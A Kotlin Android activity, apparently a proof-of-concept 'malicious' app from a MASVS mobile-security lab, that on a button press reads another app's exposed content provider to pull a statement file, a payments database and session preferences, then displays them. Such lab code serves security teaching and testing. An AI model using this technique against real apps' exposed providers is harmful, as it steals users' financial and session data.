package com.themis.masvs_malicious

import android.net.Uri
import android.os.Bundle
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Button
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Text
import androidx.compose.material3.darkColorScheme
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.unit.dp
import androidx.core.net.toUri

class MainActivity : ComponentActivity() {
    private var statement by mutableStateOf("")

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContent {
            MaterialTheme(colorScheme = darkColorScheme()) {
                Column(
                    modifier = Modifier.fillMaxSize().padding(16.dp),
                    horizontalAlignment = Alignment.CenterHorizontally,
                    verticalArrangement = Arrangement.Center,
                ) {
                    Button(onClick = ::onButtonClick) {
                        Text(text = "Button")
                    }
                    Text(text = statement, color = Color.White)
                }
            }
        }
    }

    private fun onButtonClick() {
        Thread {
            statement = try {
                contentResolver.openInputStream(STATEMENT_URI)
                    ?.bufferedReader()
                    ?.use { it.readText() }
                    ?: "Could not open $STATEMENT_URI"
            } catch (e: Exception) {
                Log.e("A", "Failed to read statement", e)
                "Error: ${e.message}"
            }

            statement += try {
                contentResolver.openInputStream(DB_URI)
                    ?.bufferedReader()
                    ?.use { it.readText() }
                    ?: "Could not open $DB_URI"
            } catch (e: Exception) {
                Log.e("A", "Failed to read db", e)
                "Error: ${e.message}"
            }

            statement += try {
                contentResolver.openInputStream(PREFS_URI)
                    ?.bufferedReader()
                    ?.use { it.readText() }
                    ?: "Could not open $PREFS_URI"
            } catch (e: Exception) {
                Log.e("A", "Failed to read prefs", e)
                "Error: ${e.message}"
            }
        }.start()
    }

    private companion object {
        val STATEMENT_URI: Uri =
            "content://com.themis.masvs_storage.statements/files/statement.txt".toUri()

        val DB_URI: Uri =
            "content://com.themis.masvs_storage.statements/databases/payments.db".toUri()

        val PREFS_URI: Uri =
            "content://com.themis.masvs_storage.statements/shared_prefs/session.xml".toUri()


    }
}
